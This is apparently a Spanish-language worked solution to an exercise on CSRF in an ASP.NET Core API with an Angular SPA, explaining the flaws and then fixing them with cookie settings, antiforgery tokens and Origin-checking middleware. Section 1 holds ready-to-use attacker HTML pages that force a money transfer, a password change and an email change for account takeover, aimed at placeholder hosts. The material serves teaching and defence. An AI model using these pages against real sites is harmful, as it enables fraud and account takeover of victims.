# CSRF en una Web API ASP.NET Core + SPA Angular: resolución

Convenciones: la aplicación legítima es `https://banco.example` (la SPA y la API en el mismo origen) y el atacante controla `https://atacante.example`.

## 1. Acciones vulnerables y páginas del atacante

Las tres acciones son vulnerables por el mismo motivo. Se autentican **sólo** con una cookie que el navegador agrega sola ("credencial ambiente"), y ninguna pide un secreto que el sitio del atacante no pueda conocer.

| Acción | Página del atacante | ¿Funciona con SameSite=None? | ¿Funciona con Lax? | ¿Funciona con Strict? |
|---|---|---|---|---|
| (A) `POST /transfer` (form) | `<form method=POST>` que se envía solo | Sí | No | No |
| (B) `POST /password` (JSON) | `<form enctype="text/plain">` con un cuerpo que imita JSON | Sólo si el servidor acepta text/plain (ver nota) | No | No |
| (C) `GET /email?value=` | `<img src>` | Sí | **No** | No |
| (C) `GET /email?value=` | Navegación de nivel superior (form GET, `location.href`, `<a>`, meta refresh) | Sí | **Sí** | No |

**Nota sobre (B).** Un formulario HTML no puede enviar `Content-Type: application/json`. Si se usa `fetch` con ese Content-Type, el navegador manda primero un preflight CORS que el atacante no supera. El truco `enctype="text/plain"` arma el cuerpo `{"newPassword":"Pwned123!","x":"="}`. Pero con `[ApiController]` + `[FromBody]`, ASP.NET Core responde **415** a `text/plain`. La acción sigue siendo vulnerable, porque no valida ningún token. Lo que hoy la protege es casual: alcanza con agregar un input formatter que acepte texto plano, o con una política CORS permisiva con credenciales, para que el ataque funcione. Eso no es una defensa anti-CSRF.

### Páginas del atacante

**(A) Transferencia: `A-transfer.html`**

```html
<!DOCTYPE html>
<!-- (A) CSRF sobre POST /api/account/transfer (body form-urlencoded)
     Página alojada en https://atacante.example
     - Funciona si la cookie de sesión es SameSite=None.
     - NO funciona con SameSite=Lax/Strict: un POST cross-site no lleva la cookie.
       (Excepción histórica de Chrome "Lax+POST" de 2 minutos: sólo aplica a cookies
        SIN atributo SameSite explícito; por eso hay que declararlo siempre.) -->
<html>
  <body onload="document.forms[0].submit()">
    <form action="https://banco.example/api/account/transfer" method="POST">
      <input type="hidden" name="to" value="ES9121000418450200051332">
      <input type="hidden" name="amount" value="500">
    </form>
  </body>
</html>
```

**(B) Cambio de contraseña: `B-password.html`**

```html
<!DOCTYPE html>
<!-- (B) CSRF sobre POST /api/account/password (body JSON)
     Un formulario HTML no puede enviar Content-Type: application/json, y un fetch()
     con ese Content-Type dispara un preflight CORS que el atacante no supera.
     Truco clásico: enctype="text/plain" arma un cuerpo que *parece* JSON:
         {"newPassword":"Pwned123!","x":"="}
     IMPORTANTE: con [ApiController] + [FromBody], ASP.NET Core sólo acepta
     application/json, text/json y application/*+json y responde 415 a text/plain.
     La acción es vulnerable (no valida ningún token) y su "protección" actual es
     accidental: basta con que alguien agregue un input formatter que acepte
     text/plain, o una política CORS permisiva con AllowCredentials, para que sea
     explotable. Requiere además SameSite=None (es un POST cross-site). -->
<html>
  <body onload="document.forms[0].submit()">
    <form action="https://banco.example/api/account/password" method="POST" enctype="text/plain">
      <input type="hidden" name='{"newPassword":"Pwned123!","x":"' value='"}'>
    </form>
  </body>
</html>
```

**(C) Cambio de email con `<img>`: `C-email-img.html`**

```html
<!DOCTYPE html>
<!-- (C) CSRF sobre GET /api/account/email  -  variante <img>
     Una imagen es una sub-petición (no navegación de nivel superior): el navegador
     sólo adjunta la cookie si ésta es SameSite=None. Con Lax/Strict NO funciona.
     Ver C-email-lax.html para la variante que sí funciona con SameSite=Lax. -->
<html>
  <body>
    <img src="https://banco.example/api/account/email?value=atacante@evil.example"
         width="1" height="1" style="display:none" alt="">
  </body>
</html>
```

**(C) Cambio de email con navegación (funciona con Lax): `C-email-lax.html`**

```html
<!DOCTYPE html>
<!-- (C) CSRF sobre GET /api/account/email  -  variante que funciona con SameSite=Lax
     SameSite=Lax adjunta la cookie en navegaciones de NIVEL SUPERIOR con método
     "seguro" (GET). Un formulario GET auto-enviado (o location.href, o un <a>)
     es exactamente eso, así que la cookie de sesión viaja y el email cambia.
     Con SameSite=Strict no funcionaría, pero la solución correcta es no mutar
     estado con GET (punto 4). -->
<html>
  <body onload="document.forms[0].submit()">
    <form action="https://banco.example/api/account/email" method="GET">
      <input type="hidden" name="value" value="atacante@evil.example">
    </form>
    <!-- Alternativas equivalentes:
         <script>location.href = "https://banco.example/api/account/email?value=atacante@evil.example";</script>
         <meta http-equiv="refresh" content="0;url=https://banco.example/api/account/email?value=atacante@evil.example"> -->
  </body>
</html>
```

### ¿Cuál se explota aun con SameSite=Lax? La (C), y por qué

`SameSite=Lax` bloquea la cookie en las **sub-peticiones** cross-site (POST, `<img>`, `<iframe>`, fetch). En cambio la **envía en las navegaciones de nivel superior con métodos "seguros"** (GET). La idea es que el usuario siga logueado cuando entra desde un link externo. Lax supone que un GET no cambia estado. (C) rompe esa suposición, así que una navegación del atacante a `/api/account/email?value=atacante@evil.example` llega con la cookie de sesión y cambia el email. Con el email cambiado, el atacante pide "olvidé mi contraseña" y **toma la cuenta**.

Hay dos detalles más:
- La variante `<img>` **no** funciona con Lax, porque una imagen no es una navegación de nivel superior. Con Lax hace falta el form GET o `location.href`.
- (A) y (B) quedan cubiertas por Lax. Chrome tenía una excepción "Lax+POST" de 2 minutos, pero sólo para cookies **sin** el atributo SameSite declarado. Por eso conviene declararlo siempre de forma explícita.

---

## 2. Corrección del servidor

- **Cookie de sesión**:
  - `HttpOnly = true`: JavaScript no la puede leer, lo que mitiga su robo por XSS.
  - `SecurePolicy = Always`: sólo viaja por HTTPS.
  - `SameSite = Strict`: no viaja en ninguna petición iniciada desde otro sitio.
  - Nombre con prefijo `__Host-`: el navegador exige Secure, `Path=/` y que no haya `Domain`, así que un subdominio no la puede pisar.

  `Strict` no le complica la vida a la SPA. Las llamadas a `/api` salen de la propia SPA (same-site), así que siempre llevan la cookie. Lo único que cambia es la primera navegación desde un link externo, que llega sin cookie, y una SPA no depende de eso.
- **`AddAntiforgery`** con `HeaderName = "X-XSRF-TOKEN"`. La cookie interna del antiforgery (`__Host-antiforgery`) también es HttpOnly, Secure y Strict.
- **Filtro global** `options.Filters.Add(new AutoValidateAntiforgeryTokenAttribute())`. Valida el token en **todo** método que no sea GET, HEAD, OPTIONS o TRACE. La ventaja frente a poner el atributo acción por acción es que un endpoint nuevo queda protegido por defecto. Olvidarse no genera un agujero, y para excluir algo hay que escribir un `[IgnoreAntiforgeryToken]` explícito que se ve en el code review.


**`Program.cs` corregido**

```csharp
// CÓDIGO CORREGIDO
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Mvc;
using MiApp.Security;

var builder = WebApplication.CreateBuilder(args);

// builder.Services.AddDbContext<AppDbContext>(...);  // sin cambios respecto del original

builder.Services
    .AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(options =>
    {
        // Prefijo __Host-: el navegador sólo la acepta si es Secure, Path=/ y sin Domain,
        // lo que impide que un subdominio hermano la sobrescriba (cookie tossing).
        options.Cookie.Name = "__Host-session";
        options.Cookie.HttpOnly = true;                           // JS no puede leerla (mitiga robo por XSS)
        options.Cookie.SecurePolicy = CookieSecurePolicy.Always;  // sólo viaja por HTTPS
        options.Cookie.SameSite = SameSiteMode.Strict;            // no viaja en peticiones cross-site
        options.Cookie.Path = "/";

        options.ExpireTimeSpan = TimeSpan.FromMinutes(30);
        options.SlidingExpiration = true;

        // Es una API: devolver 401/403 en lugar de redirigir a una página de login.
        options.Events.OnRedirectToLogin = ctx =>
        {
            ctx.Response.StatusCode = StatusCodes.Status401Unauthorized;
            return Task.CompletedTask;
        };
        options.Events.OnRedirectToAccessDenied = ctx =>
        {
            ctx.Response.StatusCode = StatusCodes.Status403Forbidden;
            return Task.CompletedTask;
        };
    });

builder.Services.AddAntiforgery(options =>
{
    // Angular envía el token en este header (nombre por defecto de HttpClient).
    options.HeaderName = "X-XSRF-TOKEN";

    // Cookie interna del antiforgery ("cookie token"). NO es la XSRF-TOKEN que lee Angular:
    // ésta queda HttpOnly y es la mitad que el servidor compara contra el header.
    options.Cookie.Name = "__Host-antiforgery";
    options.Cookie.HttpOnly = true;
    options.Cookie.SecurePolicy = CookieSecurePolicy.Always;
    options.Cookie.SameSite = SameSiteMode.Strict;
    options.Cookie.Path = "/";
});

builder.Services.AddControllers(options =>
{
    // Filtro GLOBAL: valida el token en todo método que no sea GET, HEAD, OPTIONS o TRACE.
    // Una acción nueva queda protegida por defecto; excluir algo exige un
    // [IgnoreAntiforgeryToken] explícito y visible en code review.
    options.Filters.Add(new AutoValidateAntiforgeryTokenAttribute());
});

// Bonus (punto 7): segunda capa, validación de Origin.
builder.Services.Configure<OriginValidationOptions>(
    builder.Configuration.GetSection(OriginValidationOptions.SectionName));

var app = builder.Build();

if (!app.Environment.IsDevelopment())
{
    app.UseHsts();
}

app.UseHttpsRedirection();
app.UseMiddleware<OriginValidationMiddleware>();   // corta antes de autenticar/ejecutar la acción
app.UseAuthentication();
app.UseAuthorization();
app.MapControllers();
app.Run();
```

---

## 3. Endpoint que entrega el token

`GET /api/antiforgery/token` llama a `IAntiforgery.GetAndStoreTokens(HttpContext)`, que genera **un par de tokens**:

1. El **cookie token**: el propio antiforgery lo escribe en `__Host-antiforgery`, una cookie HttpOnly.
2. El **request token**: el endpoint lo copia en la cookie `XSRF-TOKEN` con `HttpOnly = false`, `Secure`, `SameSite=Strict` y `Path=/`.

Al validar, el servidor exige que el header `X-XSRF-TOKEN` (el request token) **forme pareja** con el cookie token y que esté ligado a la **identidad del usuario actual**. Por eso la SPA tiene que volver a pedir el token después del login y del logout. El endpoint es `[AllowAnonymous]` para que el propio POST de login también lleve token, lo que protege contra el "login CSRF".

**`Controllers/AntiforgeryController.cs`**

```csharp
// Endpoint que entrega el token anti-CSRF a la SPA (punto 3).
using Microsoft.AspNetCore.Antiforgery;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Mvc;

namespace MiApp.Controllers;

[ApiController]
[Route("api/antiforgery")]
public class AntiforgeryController : ControllerBase
{
    private readonly IAntiforgery _antiforgery;
    public AntiforgeryController(IAntiforgery antiforgery) => _antiforgery = antiforgery;

    // GET /api/antiforgery/token
    // La SPA lo llama al iniciar y DE NUEVO después de login/logout: el token queda
    // ligado a la identidad del usuario, y uno emitido como anónimo no valida para
    // un usuario autenticado (ni viceversa).
    // Es anónimo a propósito, para que también el POST de login lleve token
    // (protege contra "login CSRF"). Es GET, así que el filtro global no lo valida.
    [AllowAnonymous]
    [HttpGet("token")]
    public IActionResult GetToken()
    {
        // GetAndStoreTokens:
        //  - genera el par (cookie token, request token);
        //  - escribe el cookie token en la cookie HttpOnly "__Host-antiforgery";
        //  - agrega Cache-Control: no-cache, no-store para que la respuesta no se cachee.
        var tokens = _antiforgery.GetAndStoreTokens(HttpContext);

        // El request token se entrega en una cookie legible por JS para que Angular
        // lo copie al header X-XSRF-TOKEN.
        Response.Cookies.Append("XSRF-TOKEN", tokens.RequestToken!, new CookieOptions
        {
            HttpOnly = false,              // Angular necesita leerla con document.cookie
            Secure = true,
            SameSite = SameSiteMode.Strict,
            Path = "/",                    // visible para toda la SPA
            IsEssential = true             // no depende del consentimiento de cookies (es de seguridad)
        });

        return NoContent();
    }
}

/* Después de un login exitoso, regenerar el token para la nueva identidad:

    await HttpContext.SignInAsync(CookieAuthenticationDefaults.AuthenticationScheme, principal);
    HttpContext.User = principal;                       // el antiforgery lee la identidad de aquí
    var tokens = _antiforgery.GetAndStoreTokens(HttpContext);
    Response.Cookies.Append("XSRF-TOKEN", tokens.RequestToken!, ...mismas opciones...);
*/
```

### ¿Por qué ESA cookie no es la de sesión?

- La cookie de sesión (`__Host-session`) **autentica**: quien la presenta *es* el usuario. Es HttpOnly y JavaScript nunca la ve.
- `XSRF-TOKEN` **no autentica a nadie**. Sola no sirve para nada: un atacante que la tuviera sin la sesión no logra nada. Su única función es probar que la petición la armó código que corre **en el origen legítimo**.

### ¿Por qué es aceptable que JavaScript la lea?

El modelo de CSRF supone que el atacante **no ejecuta código en nuestro origen**: sólo hace que el navegador de la víctima envíe peticiones. La Same-Origin Policy impide que `atacante.example` lea `document.cookie` de `banco.example`, así que sólo nuestro JS puede leer el token y ponerlo en el header. Que el JS legítimo la lea es justamente el mecanismo de defensa.

Si el atacante consigue XSS en nuestro origen, podría leer el token, pero en ese caso ya puede hacer cualquier petición como el usuario desde la propia página. CSRF deja de ser el problema y ningún token anti-CSRF lo protege. La sesión, igualmente, sigue siendo HttpOnly y no se puede robar para usarla fuera del navegador.

---

## 4. La acción que cambia el email pasa a POST

```csharp
[HttpPost("email")]   // antes: [HttpGet("email")] con [FromQuery]
public async Task<IActionResult> ChangeEmail([FromBody] ChangeEmailDto dto) { ... }
```

**`Controllers/AccountController.cs` completo**

```csharp
// CÓDIGO CORREGIDO
// - El token anti-CSRF lo exige el filtro global AutoValidateAntiforgeryTokenAttribute
//   (Program.cs); por eso aquí no hay [ValidateAntiForgeryToken] acción por acción.
// - (C) pasa de GET a POST: el filtro global ignora GET/HEAD/OPTIONS/TRACE, así que
//   mientras siguiera siendo GET quedaría SIN validar aunque el filtro estuviera activo.
using System.Security.Claims;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.Mvc;

namespace MiApp.Controllers;

[Authorize]
[ApiController]
[Route("api/[controller]")]
public class AccountController : ControllerBase
{
    private readonly AppDbContext _db;
    public AccountController(AppDbContext db) => _db = db;

    // (A) POST /api/account/transfer  -  protegida por el filtro global.
    // La SPA sigue pudiendo enviar form-urlencoded; si se prefiere JSON, cambiar a [FromBody] + DTO.
    [HttpPost("transfer")]
    public async Task<IActionResult> Transfer([FromForm] string to, [FromForm] decimal amount)
    {
        var userId = User.FindFirstValue(ClaimTypes.NameIdentifier);
        await _db.CreateTransferAsync(userId!, to, amount);
        return Ok();
    }

    // (B) POST /api/account/password  -  protegida por el filtro global.
    // (Hardening recomendado, fuera de la consigna: pedir también la contraseña actual.)
    [HttpPost("password")]
    public async Task<IActionResult> ChangePassword([FromBody] ChangePasswordDto dto)
    {
        var userId = User.FindFirstValue(ClaimTypes.NameIdentifier);
        await _db.SetPasswordAsync(userId!, dto.NewPassword);
        return NoContent();
    }

    // (C) CORREGIDO: antes GET /api/account/email?value=...
    //     ahora      POST /api/account/email   Body (JSON): { "value": "nuevo@correo.com" }
    // Se usa POST por coherencia con el resto; [HttpPut("email")] sería igual de válido
    // (PUT también es validado por el filtro global).
    // El valor viaja en el body y no en la query string: no queda en logs, historial ni Referer.
    [HttpPost("email")]
    public async Task<IActionResult> ChangeEmail([FromBody] ChangeEmailDto dto)
    {
        var userId = User.FindFirstValue(ClaimTypes.NameIdentifier);
        await _db.SetEmailAsync(userId!, dto.Value);
        return NoContent();
    }
}

public record ChangePasswordDto(string NewPassword);
public record ChangeEmailDto([property: System.ComponentModel.DataAnnotations.EmailAddress] string Value);
```

Hay dos motivos, y los dos son necesarios:
1. **Semántica HTTP**: GET tiene que ser seguro e idempotente. Por eso SameSite=Lax deja pasar la cookie en los GET de nivel superior (punto 1).
2. **El filtro global ignora GET**. `AutoValidateAntiforgeryTokenAttribute` no valida GET, HEAD, OPTIONS ni TRACE. Si (C) siguiera siendo GET, quedaría **sin protección aunque el filtro estuviera configurado**.

Además, el email ahora viaja en el body y no en la URL, así que no queda en logs, en el historial ni en el header Referer. `PUT` sería igual de válido, porque también se valida.

---

## 5. Cómo cierra el circuito Angular

1. Al arrancar, la SPA llama a `GET /api/antiforgery/token` (`provideAppInitializer`, ver el código más abajo) y el servidor deja la cookie `XSRF-TOKEN`.
2. `HttpClient` trae registrado el interceptor `HttpXsrfInterceptor`. En cada petición, el `HttpXsrfTokenExtractor` lee la cookie `XSRF-TOKEN` desde `document.cookie` y vuelve a leerla si cambió. El interceptor copia su valor en el header `X-XSRF-TOKEN`. Los nombres se configuran con `withXsrfConfiguration` y tienen que coincidir con los del servidor.
3. ASP.NET compara el header con la cookie `__Host-antiforgery` y con el usuario. Si coinciden, la acción se ejecuta. Si no, responde **400 Bad Request**.

**`app.config.ts` (Angular)**

```typescript
// Angular: configuración del HttpClient + obtención del token al iniciar.
import { ApplicationConfig, inject, provideAppInitializer } from '@angular/core';
import { HttpClient, provideHttpClient, withXsrfConfiguration } from '@angular/common/http';
import { firstValueFrom } from 'rxjs';

export const appConfig: ApplicationConfig = {
  providers: [
    provideHttpClient(
      // Nombres por defecto de Angular: cookie XSRF-TOKEN y header X-XSRF-TOKEN.
      // Deben coincidir con la cookie que emite AntiforgeryController y con
      // AntiforgeryOptions.HeaderName en Program.cs.
      withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' })
    ),
    // Antes de arrancar la SPA pide el token: la respuesta deja la cookie XSRF-TOKEN.
    // URL RELATIVA: el interceptor XSRF de Angular sólo actúa sobre URLs relativas/same-origin.
    // Repetir esta llamada después de login y logout (el token está ligado a la identidad).
    provideAppInitializer(() =>
      firstValueFrom(inject(HttpClient).get('/api/antiforgery/token'))
    ),
  ],
};
```

**Cuándo agrega el header:**
- **Métodos**: todos los que **no** son GET ni HEAD, es decir POST, PUT, PATCH y DELETE (también OPTIONS u otros si se usan).
- **URLs**: sólo las **relativas** al origen de la SPA, como `/api/...`. Las versiones recientes de Angular aceptan también URLs absolutas que apunten al mismo origen. Nunca lo agrega a otro origen.

**Cuándo NO lo agrega:**
- En peticiones GET o HEAD.
- Cuando la URL es absolutamente de otro origen (`https://api.otro.com/...`), o, en versiones más viejas, cualquier URL absoluta. Esto es deliberado, para no filtrar el token a terceros.
- Cuando la cookie `XSRF-TOKEN` no existe o está vacía (por ejemplo, si todavía no se llamó al endpoint del punto 3).
- Cuando la petición ya trae ese header.
- Cuando se desactivó con `withNoXsrfProtection()`, o fuera del navegador (en SSR no hay `document.cookie`).

### ¿Y si la API vive en otro dominio?

Pasan dos cosas a la vez: Angular **no envía** el header porque la URL es de otro origen, y además **no puede leer** una cookie emitida por otro host. El circuito se corta y todas las mutaciones fallan con 400. Hay tres salidas, ordenadas de mejor a peor:

1. **Hacerla same-origin** (recomendado): un reverse proxy (nginx, YARP, el proxy del dev server) que sirva la API bajo `https://banco.example/api`. Todo lo de esta solución sigue igual.
2. **Subdominios del mismo sitio** (`app.banco.example` → `api.banco.example`):
   - Emitir `XSRF-TOKEN` con `Domain=banco.example`. No puede usar el prefijo `__Host-`.
   - Escribir un interceptor propio que agregue el header a las URLs de la API.
   - Usar `withCredentials: true`.
   - Configurar CORS con `WithOrigins("https://app.banco.example").AllowCredentials().WithHeaders("X-XSRF-TOKEN", "Content-Type")`. Nunca usar un comodín con credenciales.

   SameSite=Strict sigue sirviendo porque los dos son same-site.
3. **Sitios distintos de verdad** (`banco-app.com` → `banco-api.com`): la cookie de sesión tendría que ser `SameSite=None`, que es justo lo que habilita CSRF, y además los navegadores bloquean cada vez más las cookies de terceros. En ese escenario conviene abandonar las cookies y autenticar con un **bearer token en el header `Authorization`**. Como el navegador no lo adjunta solo, no hay CSRF clásico.

---

## 6. ¿Por qué el atacante no puede leer ni adivinar el token?

**No lo puede leer:**
- La Same-Origin Policy impide que `atacante.example` lea `document.cookie` de `banco.example`.
- Puede *disparar* `GET /api/antiforgery/token`, pero no puede *leer la respuesta*, porque no hay CORS que lo habilite. Con SameSite=Strict, esa petición ni siquiera lleva las cookies de la víctima.
- Un formulario o un `<img>` no puede agregar headers. Un `fetch` con un header personalizado (`X-XSRF-TOKEN`) dispara un preflight CORS que el servidor no aprueba.
- El token no viaja en URLs ni en el HTML, así que tampoco se filtra por Referer, historial o logs.

**No lo puede adivinar ni fabricar:**
- Tiene 128 bits aleatorios, lo que hace inviable probarlo por fuerza bruta.
- Está protegido con **Data Protection**: cifrado y autenticado con una clave que sólo tiene el servidor. No se puede fabricar uno válido.
- Está **ligado al par** (cookie token, request token) **y a la identidad del usuario**. Un token válido que el atacante obtenga con su propia cuenta no sirve contra la víctima.

### ¿Y si el servidor validara sólo que el header "exista"?

El token dejaría de ser un secreto: `X-XSRF-TOKEN: x` pasaría. La protección quedaría reducida a "un sitio ajeno no puede agregar headers personalizados", que es más débil y frágil:
- Alcanzaría con **cualquier** forma de mandar un header a la API: una política CORS mal configurada (reflejar el Origin con `AllowCredentials`), una página de un subdominio hermano que sea same-site y que el atacante controle o tenga con XSS, un bug del navegador o una extensión, o técnicas históricas como Flash o redirects 307.
- No hay ligadura con el usuario ni con la sesión: el "token" es una constante que conoce todo el mundo.

Una variante igual de mala sería validar sólo que "el header sea igual a la cookie" (un *double-submit* ingenuo). Un subdominio podría plantar las dos cosas (*cookie tossing*). La implementación de ASP.NET lo evita porque el cookie token está cifrado y ligado al usuario, y el prefijo `__Host-` impide que un subdominio sobrescriba la cookie.

---

## 7. Bonus: validación de Origin

En todo método que modifica estado, el middleware hace tres comprobaciones:
1. Si `Sec-Fetch-Site: cross-site`, rechaza.
2. Toma `Origin` o, si no viene, el origen del `Referer`, y exige que esté en la lista blanca `OriginValidation:AllowedOrigins` de `appsettings.json`.
3. Si no hay `Origin` ni `Referer`, o el valor es `"null"`, rechaza con **403**. Es la política estricta. Si algún cliente legítimo que no es un navegador necesitara pasar, habría que exceptuarlo de forma explícita.

El middleware corre antes de la autenticación y de MVC, así que la petición se corta antes de llegar a la acción.

**`Security/OriginValidationMiddleware.cs`**

```csharp
// Bonus (punto 7): validación de Origin como segunda capa anti-CSRF.
using Microsoft.Extensions.Options;

namespace MiApp.Security;

public sealed class OriginValidationOptions
{
    public const string SectionName = "OriginValidation";

    // Orígenes exactos (esquema + host + puerto, sin barra final), p. ej. "https://banco.example".
    public string[] AllowedOrigins { get; set; } = [];
}

public sealed class OriginValidationMiddleware
{
    private readonly RequestDelegate _next;
    private readonly HashSet<string> _allowed;
    private readonly ILogger<OriginValidationMiddleware> _logger;

    public OriginValidationMiddleware(
        RequestDelegate next,
        IOptions<OriginValidationOptions> options,
        ILogger<OriginValidationMiddleware> logger)
    {
        _next = next;
        _logger = logger;
        _allowed = new HashSet<string>(
            options.Value.AllowedOrigins.Select(o => o.TrimEnd('/')),
            StringComparer.OrdinalIgnoreCase);

        if (_allowed.Count == 0)
            throw new InvalidOperationException("OriginValidation:AllowedOrigins está vacío.");
    }

    public async Task InvokeAsync(HttpContext context)
    {
        var method = context.Request.Method;

        // Mismo criterio que AutoValidateAntiforgeryToken: sólo métodos que modifican estado.
        if (HttpMethods.IsGet(method) || HttpMethods.IsHead(method) ||
            HttpMethods.IsOptions(method) || HttpMethods.IsTrace(method))
        {
            await _next(context);
            return;
        }

        // 1) Fetch Metadata: si el navegador declara la petición como cross-site, rechazar.
        var fetchSite = context.Request.Headers["Sec-Fetch-Site"].ToString();
        if (string.Equals(fetchSite, "cross-site", StringComparison.OrdinalIgnoreCase))
        {
            await RejectAsync(context, $"Sec-Fetch-Site={fetchSite}");
            return;
        }

        // 2) Origin (los navegadores lo envían en todo POST/PUT/PATCH/DELETE).
        //    Si falta, se usa el origen del Referer como respaldo.
        string? source = context.Request.Headers.Origin.ToString();
        if (string.IsNullOrEmpty(source))
        {
            source = Uri.TryCreate(context.Request.Headers.Referer.ToString(), UriKind.Absolute, out var referer)
                ? referer.GetLeftPart(UriPartial.Authority)
                : null;
        }

        // Sin Origin ni Referer => rechazar (política estricta). "null" (iframes sandbox,
        // data:, file:, algunos redirects) tampoco está en la lista blanca y se rechaza.
        if (string.IsNullOrEmpty(source) || !_allowed.Contains(source.TrimEnd('/')))
        {
            await RejectAsync(context, $"Origin/Referer='{source ?? "<ausente>"}'");
            return;
        }

        await _next(context);
    }

    private Task RejectAsync(HttpContext context, string reason)
    {
        _logger.LogWarning("Petición {Method} {Path} rechazada por posible CSRF: {Reason}",
            context.Request.Method, context.Request.Path, reason);
        context.Response.StatusCode = StatusCodes.Status403Forbidden;
        return Task.CompletedTask;
    }
}
```

**`appsettings.json`**

```json
{
  "OriginValidation": {
    "AllowedOrigins": [ "https://banco.example" ]
  },
  "Logging": {
    "LogLevel": {
      "Default": "Information",
      "Microsoft.AspNetCore": "Warning"
    }
  },
  "AllowedHosts": "banco.example"
}
```

### Qué cubre que el token no cubre

| Escenario | Token | Origin |
|---|---|---|
| Un endpoint excluido por error (`[IgnoreAntiforgeryToken]`, un endpoint minimal API fuera de MVC, un controller nuevo sin el filtro) | No protege | Protege, porque es middleware y se aplica a todo |
| **Login CSRF** o endpoints anónimos que se llaman antes de tener token | Depende de que la SPA haya pedido uno | Protege |
| **Token filtrado** (en logs, en un header de debug, por un fallo del endpoint del punto 3) | Ya no protege | Protege: el atacante tiene el token pero no puede falsificar `Origin` desde un navegador |
| **Subdominio hermano** comprometido (`blog.banco.example`) | Lo complica, pero SameSite lo considera same-site y la cookie viaja | Protege: el Origin es distinto aunque el sitio sea el mismo |
| Cookie tossing o inyección de cookies desde un subdominio o HTTP | Lo mitiga el prefijo `__Host-` | Protege |
| XSS en nuestro propio origen | No protege | No protege, porque el Origin es legítimo |

La gracia es que `Origin` lo pone el **navegador**, no la página, y JavaScript no lo puede modificar (es un *forbidden header*). La validación no depende de que la SPA haga nada bien. No reemplaza al token: algunos proxies o clientes viejos lo omiten, y por eso la política estricta tiene un costo. Pero como segunda capa cubre justamente los errores de configuración y las filtraciones que dejan sin efecto al token.
